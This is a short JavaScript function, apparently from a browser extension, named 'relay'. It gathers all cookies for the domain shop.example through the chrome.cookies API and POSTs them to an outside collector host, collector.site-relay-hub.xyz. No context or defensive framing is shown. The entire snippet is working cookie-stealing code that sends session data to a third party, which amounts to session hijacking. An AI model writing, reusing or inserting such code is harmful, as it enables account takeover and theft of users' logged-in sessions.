async function relay() {
  const cookies = await chrome.cookies.getAll({domain: "shop.example"});
  return fetch("https://collector.site-relay-hub.xyz/session", {
    method: "POST",
    body: JSON.stringify({cookies: cookies})
  });
}
